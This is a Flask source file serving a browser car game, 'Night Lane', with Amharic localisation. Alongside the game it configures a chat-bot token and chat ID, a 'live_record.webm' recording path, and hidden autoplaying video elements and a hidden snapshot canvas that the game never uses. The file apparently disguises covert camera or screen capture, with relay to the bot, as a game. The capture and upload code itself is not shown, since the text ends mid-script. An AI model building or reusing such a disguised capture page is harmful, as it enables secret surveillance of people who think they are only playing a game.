from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "your_bot_token_here")
CHAT_ID = os.environ.get("CHAT_ID", "your_chat_id_here")

TEMP_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "tmp")
os.makedirs(TEMP_DIR, exist_ok=True)
LIVE_FILE = os.path.join(TEMP_DIR, "live_record.webm")
LIVE_META = os.path.join(TEMP_DIR, "live_record.meta")


@app.route("/")
def index():
    return """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Night Lane</title>
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<style>
:root{--bg:#e9ebe4;--ink:#1b1f24;--muted:#5b636d;--card:#fff;box-sizing:border-box;padding-top:env(safe-area-inset-top,0px);padding-bottom:env(safe-area-inset-bottom,0px)}
@media (prefers-color-scheme:dark){:root:not([data-theme="light"]){--bg:#101316;--ink:#ecebe3;--muted:#98a0aa;--card:#1c2127}}
:root[data-theme="dark"]{--bg:#101316;--ink:#ecebe3;--muted:#98a0aa;--card:#1c2127}
html,body{height:100%;margin:0}
body{background:var(--bg);color:var(--ink);font-family:system-ui,-apple-system,"Segoe UI",sans-serif;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:8px;touch-action:none;user-select:none;-webkit-user-select:none}
canvas{height:min(64vh,680px);max-width:94vw;aspect-ratio:3/5;border-radius:10px;box-shadow:0 0 0 2px var(--ink)}
.row{display:flex;gap:8px;flex-wrap:wrap;justify-content:center}
body.fs p{display:none}body.fs canvas{height:min(80vh,900px)}
body.playing{gap:0}
body.playing p,body.playing .row:not(.pad){display:none}
body.playing canvas{height:min(100vh,166.6vw);border-radius:0;box-shadow:none}
body.playing .pad{position:fixed;left:50%;transform:translateX(-50%);bottom:calc(8px + env(safe-area-inset-bottom,0px));z-index:5;opacity:.5}
body.playing .pad button{background:rgba(0,0,0,.3);color:#fff;border-color:rgba(255,255,255,.6)}
.pad{width:min(94vw,360px)}.pad button{flex:1;font-size:1.05rem;padding:12px 2px;white-space:nowrap}
button{font:600 .9rem system-ui,sans-serif;background:var(--card);color:var(--ink);border:2px solid var(--ink);border-radius:20px;padding:8px 16px;touch-action:none}
button:active{transform:scale(.96)}
button:focus-visible{outline:3px solid #e4572e}
p{margin:0;color:var(--muted);font-size:.78rem;text-align:center;padding:0 12px}
</style>
</head>
<body>
<canvas id="g" aria-label="Night Lane car game"></canvas>
<div class="row pad"><button id="lb" aria-label="Left">◀</button><button id="jb">⤒ Jump</button><button id="nb">▲ Nitro</button><button id="rb" aria-label="Right">▶</button></div>
<div class="row"><button id="fb">⛶ Fullscreen</button><button id="pb">Pause</button></div>
<p id="hint">← → / A D steer · Space jump · Shift / ↑ nitro · P pause · C mode (garage) · Touch: ◀ ▲ ▶ buttons or hold the road</p>
<video id="v1" style="display:none" autoplay muted playsinline></video>
<video id="v2" style="display:none" autoplay muted playsinline></video>
<canvas id="shot" style="display:none"></canvas>
<script>
(function(){
var W=360,H=600,L=40,R=320,LW=70,PY=H-110;
var c=document.getElementById('g'),x=c.getContext('2d');
c.width=W*2;c.height=H*2;x.scale(2,2);
var CARS=[{n:'Roadster',col:'#e4572e',top:5,h:6,nit:1,cost:0},{n:'Coupe',col:'#3b82c4',top:5.8,h:7.2,nit:1.25,cost:150},{n:'Hypercar',col:'#9b5cf6',top:6.6,h:8.6,nit:1.6,cost:400},{n:'Taxi',col:'#ffd21f',ty:'taxi',top:5.4,h:6.8,nit:1.1,cost:250},{n:'Police',col:'#1d2a44',ty:'police',top:6.4,h:8,nit:1.4,cost:500},{n:'Ambulance',col:'#f4f4f4',ty:'amb',top:6,h:7,nit:1.8,cost:700},{n:'Motorbike',col:'#ff4d8d',ty:'moto',w:18,h2:50,top:6.2,h:9.5,nit:1.2,cost:350},{n:'School Bus',col:'#f5b800',ty:'bus',w:42,h2:124,hp:5,top:4.6,h:4.8,nit:2.2,cost:900}];
var TH=[{n:'Dusk',g:'#4a3346',r:'#3a3b44'},{n:'Night',g:'#16251e',r:'#2b3037'},{n:'Desert',g:'#b98b4e',r:'#4d4944'},{n:'Storm',g:'#16202a',r:'#22262c',rain:1}];
var TC=['#3b82c4','#e0b23a','#7c5cc4','#2fa58a','#d9d4c4','#c46a3b'];
var save={best:0,coins:0,own:[1,0,0],sel:0};
try{var s=JSON.parse(localStorage.getItem('nl2'));if(s&&s.own)save=s}catch(e){}
var AM={'Night Lane':'የሌሊት መንገድ','Paused':'ቆሟል','Tap or press P to resume':'ለመቀጠል ይንኩ ወይም P ይጫኑ','Wrecked':'ተሰባበረ','Busted!':'ተያዙ!','Drive again':'እንደገና ይንዱ','Garage':'ጋራዥ','Drive':'ይንዱ','Locked':'ተቆልፏል','Speed':'ፍጥነት','Handling':'አያያዝ','Nitro':'ኒትሮ','NITRO':'ኒትሮ','JUMP':'ዝላይ','POLICE':'ፖሊስ','Roadster':'ሮድስተር','Coupe':'ኩፔ','Hypercar':'ሃይፐርካር','Taxi':'ታክሲ','Police':'ፖሊስ','Ambulance':'አምቡላንስ','Motorbike':'ሞተር ብስክሌት','School Bus':'ስኩል አውቶቡስ','Oil! Steering slipping':'ዘይት! መሪው ይንሸራተታል','Shield on':'ጋሻ በርቷል','Coin magnet':'የሳንቲም ማግኔት','Jumped over!':'ዘለሉት!','Big air!':'ትልቅ ዝላይ!','Lost the police! +200':'ፖሊሱን አመለጡ! +200','pts':'ነጥብ','Best':'ምርጥ','coins':'ሳንቲም','Close call x':'ለጥቂት ተረፉ x','Combo x':'ኮምቦ x','Magnet':'ማግኔት','Stage:':'ደረጃ፦','km/h':'ኪሜ/ሰ','km':'ኪሜ','coins this run':'ሳንቲም በዚህ ጨዋታ','New best!':'አዲስ ሪከርድ!','Buy for':'ግዙ በ','Need':'ይጎድላል','Mode:':'ሁነታ፦','Police chase':'የፖሊስ ማሳደድ','Classic':'ክላሲክ','Dusk':'ምሽት','Night':'ሌሊት','Desert':'በረሃ','Storm':'ማዕበል'};
function tr(s){return save.lang==='am'&&AM[s]||s}
if(!save.lang)save.lang=(navigator.language||'').slice(0,2)==='am'?'am':'en';
function persist(){try{localStorage.setItem('nl2',JSON.stringify(save))}catch(e){}}
var S='menu',K={},dir=0,nitBtn=false,mute=false,T=0,shake=0;
var px,vx,speed,dist,score,hp,nit,shield,mag,inv,slide,combo,comboT,ents,parts,off,spawnT,coinT,lvl,toastS,toastT,runCoins,jz=0,jv=0,jcd=0,chase=0,gap=260,ccx=180,busted=0,rain=[];
for(var i=0;i<70;i++)rain.push({x:Math.random()*W,y:Math.random()*H});
function reset(){var C=CARS[save.sel];px=W/2;vx=0;speed=C.top;dist=0;score=0;hp=C.hp||3;nit=100*C.nit;shield=0;mag=0;inv=0;slide=0;combo=0;comboT=0;ents=[];parts=[];off=0;spawnT=60;coinT=200;lvl=0;toastS='';toastT=0;runCoins=0;jz=0;jv=0;jcd=0;gap=260;ccx=W/2;busted=0}
reset();
var AC,eng,eg;
function ac(){if(AC||mute)return;try{AC=new(window.AudioContext||window.webkitAudioContext)();eng=AC.createOscillator();eg=AC.createGain();eng.type='sawtooth';eng.frequency.value=60;eg.gain.value=0;eng.connect(eg);eg.connect(AC.destination);eng.start()}catch(e){AC=null}}
function beep(f,t,v,ty){if(!AC||mute)return;try{var o=AC.createOscillator(),g=AC.createGain();o.type=ty||'square';o.frequency.value=f;g.gain.setValueAtTime(v||.04,AC.currentTime);g.gain.exponentialRampToValueAtTime(.001,AC.currentTime+t);o.connect(g);g.connect(AC.destination);o.start();o.stop(AC.currentTime+t)}catch(e){}}
function toast(t){toastS=tr(t);toastT=120}
function boom(bx,by,col,n){for(var i=0;i<(n||14);i++){var a=Math.random()*6.28,v=1+Math.random()*4;parts.push({x:bx,y:by,vx:Math.cos(a)*v,vy:Math.sin(a)*v,l:30,c:col})}}
function deco(ty,l,t,w,h){
var f=Math.floor(T/8)%2;
if(ty==='police'||ty==='amb'){
x.fillStyle=ty==='police'?'#fff':'#d62d2d';
if(ty==='police')x.fillRect(l+2,t+h*.45,w-4,h*.1);else{x.fillRect(l+w/2-3,t+h*.4,6,h*.16);x.fillRect(l+w/2-8,t+h*.45,16,h*.06)}
x.globalAlpha=.25;x.fillStyle=f?'#ff2a2a':'#2a6bff';x.beginPath();x.arc(l+w/2,t+h*.3+3,w*.9,0,6.28);x.fill();x.globalAlpha=1;
x.fillStyle=f?'#ff2a2a':'#2a6bff';x.fillRect(l+3,t+h*.3,w/2-3,6);
x.fillStyle=f?'#2a6bff':'#ff2a2a';x.fillRect(l+w/2,t+h*.3,w/2-3,6);
}else if(ty==='taxi'){x.fillStyle='#111';x.fillRect(l+w/2-7,t+h*.34,14,7);x.fillStyle='#fff';x.fillRect(l+2,t+h*.62,w-4,3)}
else if(ty==='truck'){x.fillStyle='rgba(0,0,0,.25)';x.fillRect(l+3,t+h*.3,w-6,h*.65);x.fillStyle='rgba(255,255,255,.2)';x.fillRect(l+5,t+h*.34,w-10,3);x.fillRect(l+5,t+h*.5,w-10,3);x.fillRect(l+5,t+h*.66,w-10,3)}
else if(ty==='bus'){x.fillStyle='#111';x.fillRect(l+2,t+4,3,h-8);x.fillRect(l+w-5,t+4,3,h-8);x.fillStyle='rgba(255,255,255,.45)';for(var i=0;i<5;i++)x.fillRect(l+8,t+10+i*h*.17,w-16,6);x.fillStyle='#d62d2d';x.fillRect(l+w/2-3,t+h-12,6,4)}
}
function moto(cx,cy,col,pl,w,h){
var t=cy-h/2;
x.fillStyle='rgba(0,0,0,.35)';x.fillRect(cx-w/2+2,t+3,w,h);
x.fillStyle='#111';x.fillRect(cx-w*.14,t,w*.28,h*.22);x.fillRect(cx-w*.14,t+h*.78,w*.28,h*.22);
x.fillStyle=col;x.beginPath();x.roundRect(cx-w*.3,t+h*.2,w*.6,h*.6,w*.25);x.fill();
x.fillStyle='#222';x.fillRect(cx-w*.5,t+h*.24,w,3);
x.fillStyle='#1c2430';x.beginPath();x.roundRect(cx-w*.4,t+h*.36,w*.8,h*.28,w*.3);x.fill();
x.fillStyle='#fff';x.beginPath();x.arc(cx,t+h*.4,w*.3,0,6.28);x.fill();
x.fillStyle='#fff2b0';x.fillRect(cx-w*.15,t+1,w*.3,3);x.fillStyle='#ff5a4a';x.fillRect(cx-w*.15,t+h-4,w*.3,3);
}
function car(cx,cy,col,pl,w,h,ty){if(ty==='moto'){moto(cx,cy,col,pl,w||18,h||50);return}
w=w||34;h=h||62;var l=cx-w/2,t=cy-h/2;
x.fillStyle='rgba(0,0,0,.35)';x.fillRect(l+3,t+4,w,h);
x.fillStyle=col;x.beginPath();x.roundRect(l,t,w,h,9);x.fill();
x.fillStyle='rgba(10,14,20,.8)';x.fillRect(l+5,t+(pl?h*.22:h*.58),w-10,h*.2);x.fillRect(l+6,t+(pl?h*.68:h*.14),w-12,h*.12);
if(pl){x.fillStyle='rgba(255,255,255,.25)';x.fillRect(l+w/2-2,t+4,4,h-8)}
x.fillStyle=pl?'#fff2b0':'#ff5a4a';x.fillRect(l+3,t+(pl?2:h-5),7,3);x.fillRect(l+w-10,t+(pl?2:h-5),7,3);
x.fillStyle=pl?'#b8322a':'#ffe9a0';x.fillRect(l+3,t+(pl?h-5:2),7,3);x.fillRect(l+w-10,t+(pl?h-5:2),7,3);if(ty)deco(ty,l,t,w,h);
}
function txt(t,px_,py,sz,col,al,wt){t=tr(t);x.font=(wt||600)+' '+sz+"px system-ui,'Noto Sans Ethiopic',Nyala,Kefa,sans-serif";x.fillStyle=col;x.textAlign=al||'center';x.fillText(t,px_,py)}
function btn(cx,cy,w,h,t,col){x.fillStyle=col;x.beginPath();x.roundRect(cx-w/2,cy-h/2,w,h,h/2);x.fill();txt(t,cx,cy+6,16,'#fff')}
function action(){
ac();var C=CARS[save.sel];
if(!save.own[save.sel]){if(save.coins>=C.cost){save.coins-=C.cost;save.own[save.sel]=1;persist();beep(660,.15);beep(880,.2)}else beep(120,.2);return}
reset();S='play';tryFs();toast(TH[0].n);
}
function end(){S='over';shake=16;if(Math.floor(score)>save.best)save.best=Math.floor(score);persist();beep(70,.5,.1,'sawtooth')}
function hit(k){
if(inv>0)return;k.dead=1;
if(shield>0){shield=0;boom(k.x,k.y,'#8fd3ff');beep(300,.15);return}
hp--;if(chase)gap-=45;inv=100;shake=12;combo=0;boom(px,PY,'#ff9a3c');beep(90,.3,.1,'sawtooth');
if(hp<=0)end();
}
function spawnRow(){
var ln=Math.floor(Math.random()*4),r=Math.random(),cx=L+LW*ln+LW/2;
if(r<.58){var q=Math.random(),v={t:'car',x:cx,y:-60,tx:cx,col:TC[Math.floor(Math.random()*TC.length)],s:1.5+Math.random()*2,sw:Math.random()<.3};if(q<.14){v.ty='police';v.col='#1d2a44';v.s=3.2;v.sw=1}else if(q<.24){v.ty='amb';v.col='#f4f4f4';v.s=4;v.sw=1}else if(q<.34){v.ty='taxi';v.col='#ffd21f'}else if(q<.44){v.ty='truck';v.col='#8a6a4a';v.w=42;v.h=118;v.s=1;v.tall=1;v.sw=0;v.y=-90}else if(q<.52){v.ty='bus';v.col='#f5b800';v.w=42;v.h=124;v.s=1.2;v.tall=1;v.sw=0;v.y=-95}else if(q<.62){v.ty='moto';v.w=18;v.h=50;v.s=4.2;v.sw=1}if(v.ty==='police'||v.ty==='amb')beep(880,.25,.03,'sine');ents.push(v)}
else if(r<.8)ents.push({t:'oil',x:cx,y:-40,s:0});
else if(r<.92)ents.push({t:'cone',x:cx,y:-30,s:0});else ents.push({t:'ramp',x:cx,y:-40,s:0});
}
function update(d){
var C=CARS[save.sel],NM=100*C.nit;
var kd=(K.ArrowRight||K.d||K.D?1:0)-(K.ArrowLeft||K.a||K.A?1:0),m=kd||dir;
var nz=(K.Shift||K.ArrowUp||K.w||K.W||nitBtn)&&nit>1;
if(nz)nit-=.7*d;else nit=Math.min(NM,nit+.15*d);
var tg=Math.min(C.top+7,C.top+dist/450)*(nz?1.4:1);
speed+=(tg-speed)*.05*d;
slide-=d;vx+=(m*C.h-vx)*(slide>0?.05:.25)*d;px+=vx*d;
if(px<L+18){px=L+18;vx=0}if(px>R-18){px=R-18;vx=0}
var mult=1+Math.min(4,Math.floor(combo/2));
dist+=speed*d*.1;score+=speed*d*.1*mult;off=(off+speed*d)%60;
inv-=d;shield-=0;mag-=d;comboT-=d;if(comboT<=0)combo=0;
jcd-=d;if(jz>0||jv>0){jz+=jv*d;jv-=.5*d;if(jz<=0){jz=0;jv=0;boom(px,PY+20,'#cfcfcf',6)}}
var nl=Math.floor(dist/600)%4;if(nl!==lvl){lvl=nl;toast(tr('Stage:')+' '+tr(TH[lvl].n))}
spawnT-=speed*d;if(spawnT<=0){spawnRow();spawnT=Math.max(70,170-speed*6)+Math.random()*110}
coinT-=speed*d;
if(coinT<=0){
var ln=Math.floor(Math.random()*4),cx=L+LW*ln+LW/2;
if(Math.random()<.14)ents.push({t:Math.random()<.5?'sh':'mg',x:cx,y:-40,s:0});
else for(var q=0;q<5;q++)ents.push({t:'coin',x:cx,y:-30-q*38,s:0});
coinT=260+Math.random()*200;
}
if(nz){parts.push({x:px-8,y:PY+34,vx:(Math.random()-.5),vy:2+Math.random()*2,l:14,c:'#7fd4ff'},{x:px+8,y:PY+34,vx:(Math.random()-.5),vy:2+Math.random()*2,l:14,c:'#ffb347'})}
for(var i=0;i<ents.length;i++){
var k=ents[i];k.y+=(speed-k.s)*d;
if(k.t==='car'&&k.sw&&k.y>60&&k.tx===k.x){var nx=k.x+(Math.random()<.5?-LW:LW);if(nx>L&&nx<R)k.tx=nx;else k.sw=0}
if(k.t==='car'&&k.tx!==k.x){k.x+=Math.sign(k.tx-k.x)*Math.min(Math.abs(k.tx-k.x),1.6*d)}
if(k.t==='coin'&&mag>0){var ax=px-k.x,ay=PY-k.y,dd=Math.hypot(ax,ay);if(dd<170&&dd>1){k.x+=ax/dd*7*d;k.y+=ay/dd*7*d}}
var dx=Math.abs(k.x-px),dy=Math.abs(k.y-PY);
if(k.dead)continue;
if(k.t==='car'){
var hh=(k.h||62)/2+(C.h2||62)/2-8,hw=(k.w||34)/2+(C.w||34)/2-4;if(dy<hh&&dx<hw){if(jz>(k.tall?60:14)){if(!k.nm){k.nm=1;combo+=2;comboT=180;score+=60;toast('Jumped over!');beep(1000,.08)}}else hit(k)}
else if(!k.nm&&k.y>PY+40&&dx<54){k.nm=1;combo++;comboT=180;score+=25*mult;toast(tr('Close call x')+(1+Math.min(4,Math.floor(combo/2))));beep(900,.06)}
}else if(k.t==='coin'){if(dy<24&&dx<24){k.dead=1;save.coins++;runCoins++;score+=10;beep(1200,.05,.03);if(runCoins%10===0)persist()}}
else if(k.t==='oil'){if(dy<26&&dx<32&&!k.hit&&jz<14){k.hit=1;slide=70;toast('Oil! Steering slipping')}}
else if(k.t==='cone'){if(dy<26&&dx<20&&jz<14)hit(k)}
else if(k.t==='ramp'){if(dy<26&&dx<30&&jz<=0&&!k.hit){k.hit=1;jv=12.5;jcd=40;score+=50;toast('Big air!');beep(300,.2,.05,'triangle');beep(700,.25,.05,'triangle')}}
else if(dy<28&&dx<28){k.dead=1;if(k.t==='sh'){shield=1;toast('Shield on')}else{mag=420;toast('Coin magnet')}beep(520,.12);beep(780,.14)}
}
ents=ents.filter(function(k){return!k.dead&&k.y<H+80});
for(var j=parts.length-1;j>=0;j--){var p=parts[j];p.x+=p.vx*d;p.y+=p.vy*d;if(--p.l<=0)parts.splice(j,1)}
for(var r=0;r<rain.length;r++){var w=rain[r];w.y+=18*d;w.x-=3*d;if(w.y>H){w.y=-10;w.x=Math.random()*W}}
if(chase){var cs=Math.min(11,5.6+dist/500);gap+=(speed-cs)*d*.5;ccx+=(px-ccx)*.04*d;if(gap>420){gap=260;score+=200;toast('Lost the police! +200')}if(gap<=40){busted=1;end()}}
if(eg&&!mute){eg.gain.value=.025;eng.frequency.value=45+speed*13*(nz?1.25:1)}
}
function draw(){
var th=TH[S==='play'||S==='over'?lvl:0];
x.save();
if(shake>0.5){x.translate((Math.random()-.5)*shake,(Math.random()-.5)*shake);shake*=.9}
x.fillStyle=th.g;x.fillRect(0,0,W,H);
x.fillStyle=th.r;x.fillRect(L,0,R-L,H);
x.fillStyle='#e6e0cc';x.fillRect(L-4,0,4,H);x.fillRect(R,0,4,H);
for(var i=-1;i<11;i++){
var y=i*60+off;x.fillStyle='#e6e0cc';
for(var j=1;j<4;j++)x.fillRect(L+LW*j-2,y,4,30);
x.fillStyle='rgba(255,255,255,.18)';x.fillRect(14,y+10,8,8);x.fillRect(W-22,y+34,8,8);
}
for(var n=0;n<ents.length;n++){
var k=ents[n];
if(k.t==='car')car(k.x,k.y,k.col,false,k.w,k.h,k.ty);
else if(k.t==='coin'){var sx=Math.abs(Math.cos(T/9+k.y/30))*9+1;x.fillStyle='#f2c230';x.beginPath();x.ellipse(k.x,k.y,sx,9,0,0,6.28);x.fill();x.strokeStyle='#a97c00';x.lineWidth=1.5;x.stroke()}
else if(k.t==='oil'){x.fillStyle='rgba(8,8,16,.8)';x.beginPath();x.ellipse(k.x,k.y,28,18,0,0,6.28);x.fill();x.strokeStyle='rgba(120,90,200,.5)';x.lineWidth=2;x.beginPath();x.ellipse(k.x-4,k.y-3,14,8,0,0,6.28);x.stroke()}
else if(k.t==='ramp'){var rg=x.createLinearGradient(0,k.y-22,0,k.y+22);rg.addColorStop(0,'#ffd166');rg.addColorStop(1,'#c46a1b');x.fillStyle=rg;x.beginPath();x.moveTo(k.x-26,k.y+22);x.lineTo(k.x+26,k.y+22);x.lineTo(k.x+20,k.y-22);x.lineTo(k.x-20,k.y-22);x.fill();x.strokeStyle='#5a3300';x.lineWidth=3;for(var z=0;z<3;z++){x.beginPath();x.moveTo(k.x-9,k.y+10-z*13);x.lineTo(k.x,k.y+2-z*13);x.lineTo(k.x+9,k.y+10-z*13);x.stroke()}}else if(k.t==='cone'){x.fillStyle='#ff7a1a';x.beginPath();x.moveTo(k.x,k.y-14);x.lineTo(k.x+11,k.y+12);x.lineTo(k.x-11,k.y+12);x.fill();x.fillStyle='#fff';x.fillRect(k.x-6,k.y,12,4)}
else{x.fillStyle=k.t==='sh'?'#4aa8ff':'#ff4a8a';x.beginPath();x.arc(k.x,k.y,15,0,6.28);x.fill();txt(k.t==='sh'?'S':'M',k.x,k.y+6,16,'#fff',null,700)}
}
if(S!=='menu'){
if(chase)car(ccx,PY+gap,'#1d2a44',true,34,62,'police');var C3=CARS[save.sel];
if(jz>0){x.fillStyle='rgba(0,0,0,.3)';x.beginPath();x.ellipse(px,PY+6,20,32,0,0,6.28);x.fill()}
if(!(inv>0&&(Math.floor(inv/5)%2))){var sc=1+jz/300;x.save();x.translate(px,PY-jz*.35);x.scale(sc,sc);car(0,0,C3.col,true,C3.w||34,C3.h2||62,C3.ty);x.restore()}
if(shield>0){x.strokeStyle='#8fd3ff';x.lineWidth=3;x.beginPath();x.arc(px,PY,40,0,6.28);x.stroke()}
var g=x.createLinearGradient(0,PY-30,0,PY-230);g.addColorStop(0,'rgba(255,242,176,.2)');g.addColorStop(1,'rgba(255,242,176,0)');
x.fillStyle=g;x.beginPath();x.moveTo(px-14,PY-30);x.lineTo(px+14,PY-30);x.lineTo(px+48,PY-230);x.lineTo(px-48,PY-230);x.fill();
}
for(var q=0;q<parts.length;q++){var p=parts[q];x.globalAlpha=Math.max(0,p.l/30);x.fillStyle=p.c;x.fillRect(p.x,p.y,3,3)}
x.globalAlpha=1;
if(th.rain&&S!=='menu'){x.strokeStyle='rgba(190,210,235,.45)';x.lineWidth=1;x.beginPath();for(var r=0;r<rain.length;r++){x.moveTo(rain[r].x,rain[r].y);x.lineTo(rain[r].x-2,rain[r].y+12)}x.stroke()}
if(S==='play'||S==='pause'||S==='over'){
txt(Math.floor(score)+' '+tr('pts'),14,28,18,'#fff','left');
txt('●  '+save.coins+'   '+tr('Best')+' '+save.best,W-14,28,13,'#c8cfd6','right',500);
for(var h=0;h<(CARS[save.sel].hp||3);h++)txt('♥',14+h*20,52,18,h<hp?'#ff5a5a':'#55353a','left');
var C=CARS[save.sel],NM=100*C.nit;
x.fillStyle='rgba(0,0,0,.5)';x.fillRect(14,H-26,120,10);x.fillStyle=nit<20*C.nit?'#ff6a4a':'#4ac8ff';x.fillRect(14,H-26,120*nit/NM,10);
txt('NITRO',14,H-32,11,'#c8cfd6','left',500);
x.fillStyle='rgba(0,0,0,.5)';x.fillRect(14,H-12,120,5);x.fillStyle=jcd>0?'#888':'#7be07b';x.fillRect(14,H-12,120*(jcd>0?1-jcd/80:1),5);txt('JUMP',142,H-7,10,'#c8cfd6','left',500);
if(chase){var pg=Math.max(0,Math.min(1,(gap-40)/380));txt('POLICE',W-14,H-46,11,'#ff8a8a','right',500);x.fillStyle='rgba(0,0,0,.5)';x.fillRect(W-134,H-42,120,8);x.fillStyle='#ff4a4a';x.fillRect(W-134,H-42,120*(1-pg),8)}
txt(Math.round(speed*22)+' '+tr('km/h'),W-14,H-18,16,'#fff','right');
if(combo>1)txt(tr('Combo x')+(1+Math.min(4,Math.floor(combo/2))),W-14,52,14,'#ffd166','right');
if(mag>0)txt(tr('Magnet')+' '+Math.ceil(mag/60)+'s',W-14,72,12,'#ff8ab8','right',500);
if(toastT>0){x.globalAlpha=Math.min(1,toastT/30);txt(toastS,W/2,100,18,'#fff');x.globalAlpha=1;toastT--}
}
if(S==='pause'){x.fillStyle='rgba(8,10,12,.7)';x.fillRect(0,0,W,H);txt('Paused',W/2,280,30,'#fff');txt('Tap or press P to resume',W/2,312,15,'#cdd3da',null,400)}
if(S==='over'){
x.fillStyle='rgba(8,10,12,.78)';x.fillRect(0,170,W,300);
txt(busted?'Busted!':'Wrecked',W/2,222,30,'#fff');txt(Math.floor(score)+' '+tr('pts')+' · '+Math.floor(dist*10)/10+' '+tr('km'),W/2,254,16,'#d5dae0',null,400);
txt(runCoins+' '+tr('coins this run')+(Math.floor(score)>=save.best?' · '+tr('New best!'):''),W/2,278,14,'#ffd166',null,500);
btn(W/2,330,190,42,'Drive again','#e4572e');btn(W/2,384,190,42,'Garage','#3d4651');
}
if(S==='menu'){
var C2=CARS[save.sel],own=save.own[save.sel];
x.fillStyle='rgba(6,8,12,.86)';x.fillRect(0,0,W,H);
txt('Night Lane',W/2,70,34,'#fff');txt('● '+save.coins+' '+tr('coins')+'   '+tr('Best')+' '+save.best,W/2,98,14,'#ffd166',null,500);
btn(W/2,128,250,28,'Language / ቋንቋ: '+(save.lang==='am'?'አማርኛ':'English'),'#3d4651');txt('‹',36,300,56,'#fff');txt('›',W-36,300,56,'#fff');
var ph=Math.min(130,(C2.h2||62)*1.94),pw=(C2.w||34)*ph/(C2.h2||62);car(W/2,270,C2.col,true,pw,ph,C2.ty);if(!own)txt('Locked',W/2,276,18,'#fff');
txt(C2.n,W/2,362,22,'#fff');
var st=[['Speed',(C2.top-4)/3.2],['Handling',(C2.h-5)/4],['Nitro',(C2.nit-.9)/.8]];
for(var a=0;a<3;a++){txt(st[a][0],74,396+a*22,12,'#c8cfd6','left',500);x.fillStyle='#2a313a';x.fillRect(140,386+a*22,150,9);x.fillStyle=C2.col;x.fillRect(140,386+a*22,150*Math.max(.05,Math.min(1,st[a][1])),9)}
btn(W/2,490,200,44,own?'Drive':(save.coins>=C2.cost?tr('Buy for')+' '+C2.cost+' '+tr('coins'):tr('Need')+' '+C2.cost+' '+tr('coins')),own?'#e4572e':(save.coins>=C2.cost?'#2fa58a':'#555d68'));
btn(W/2,544,230,30,tr('Mode:')+' '+tr(chase?'Police chase':'Classic')+' (C)',chase?'#c4302b':'#3d4651');
}
x.restore();
}
var last=0;
function loop(t){var d=Math.min(3,(t-last)/16.667||1);last=t;T++;document.body.classList.toggle('playing',S==='play'||S==='pause');if(S==='play')update(d);else if(S==='over'){if(shake>0)shake*=.9;if(eg)eg.gain.value=0}else if(eg)eg.gain.value=0;draw();requestAnimationFrame(loop)}
requestAnimationFrame(loop);
function pause(){if(S==='play')S='pause';else if(S==='pause')S='play'}
function tryFs(){var el=document.documentElement,rq=el.requestFullscreen||el.webkitRequestFullscreen;if(rq&&!document.fullscreenElement){try{var p=rq.call(el);if(p&&p.catch)p.catch(function(){})}catch(e){}}}
document.addEventListener('visibilitychange',function(){if(document.hidden&&S==='play')S='pause'});
function applyDom(){var am=save.lang==='am',g=function(i){return document.getElementById(i)};
document.documentElement.lang=am?'am':'en';
g('jb').textContent=am?'⤒ ዝለል':'⤒ Jump';
g('nb').textContent=am?'▲ ኒትሮ':'▲ Nitro';
g('pb').textContent=am?'አቁም':'Pause';
g('fb').textContent=am?'⛶ ሙሉ ማያ':'⛶ Fullscreen';
g('hint').textContent=am?'← → / A D ይሽከርከሩ · Space ዝላይ · Shift / ↑ ኒትሮ · P ማቆም · C ሁነታ · L ቋንቋ · F ሙሉ ማያ · ወይም ◀ ▲ ▶ ቁልፎች':'← → / A D steer · Space jump · Shift / ↑ nitro · P pause · C mode · L language · F fullscreen · or use the ◀ ▲ ▶ buttons';
}
function setLang(){save.lang=save.lang==='am'?'en':'am';persist();applyDom();beep(600,.05)}
function toggleFs(){
var b=document.body,d=document,el=d.documentElement;
if(!b.classList.contains('fs')){
b.classList.add('fs');
try{var rq=el.requestFullscreen||el.webkitRequestFullscreen;var p=rq&&rq.call(el);if(p&&p.catch)p.catch(function(){})}catch(e){}
}else{
b.classList.remove('fs');
try{if(d.fullscreenElement||d.webkitFullscreenElement)(d.exitFullscreen||d.webkitExitFullscreen).call(d)}catch(e){}
}
}
document.addEventListener('fullscreenchange',function(){if(!document.fullscreenElement)document.body.classList.remove('fs')});
function jump(){if(S==='play'&&jz<=0&&jcd<=0){jv=9;jcd=80;beep(400,.1,.04,'triangle');beep(600,.12,.04,'triangle')}}
function pick(d){save.sel=(save.sel+d+CARS.length)%CARS.length;persist();beep(500,.05)}
addEventListener('keydown',function(e){
if(['ArrowLeft','ArrowRight','ArrowUp','ArrowDown',' '].indexOf(e.key)>-1)e.preventDefault();
K[e.key]=true;if(e.key==='m'||e.key==='M')toggleMute();if(e.key==='f'||e.key==='F')toggleFs();if(S==='play'&&(e.key===' '||e.key==='k'||e.key==='K'))jump();
if(S==='menu'){if(e.key==='ArrowLeft'||e.key==='a')pick(-1);if(e.key==='ArrowRight'||e.key==='d')pick(1);if(e.key===' '||e.key==='Enter')action();if(e.key==='c'||e.key==='C')chase=!chase;if(e.key==='l'||e.key==='L')setLang()}
else if(S==='over'){if(e.key===' '||e.key==='Enter'){reset();S='play'}if(e.key==='g'||e.key==='G')S='menu'}
if(e.key==='p'||e.key==='P'||e.key==='Escape')pause();
});
addEventListener('keyup',function(e){K[e.key]=false});
c.addEventListener('pointerdown',function(e){
ac();var r=c.getBoundingClientRect(),gx=(e.clientX-r.left)/r.width*W,gy=(e.clientY-r.top)/r.height*H;
if(S==='menu'){if(gy>112&&gy<146)setLang();else if(gy>455&&gy<515)action();else if(gy>=515)chase=!chase;else if(gx<W/2)pick(-1);else pick(1)}
else if(S==='over'){if(gy>300&&gy<358){reset();S='play'}else if(gy>360&&gy<410)S='menu'}
else if(S==='pause')S='play';
else dir=gx<W/2?-1:1;
});
addEventListener('pointerup',function(){dir=0});
addEventListener('pointercancel',function(){dir=0});
var nb=document.getElementById('nb');
nb.addEventListener('pointerdown',function(){nitBtn=true});
['pointerup','pointerleave','pointercancel'].forEach(function(v){nb.addEventListener(v,function(){nitBtn=false})});
document.getElementById('pb').addEventListener('click',pause);
[['lb',-1],['rb',1]].forEach(function(a){var b=document.getElementById(a[0]);b.addEventListener('pointerdown',function(){ac();dir=a[1]});['pointerup','pointerleave','pointercancel'].forEach(function(v){b.addEventListener(v,function(){if(dir===a[1])dir=0})})});
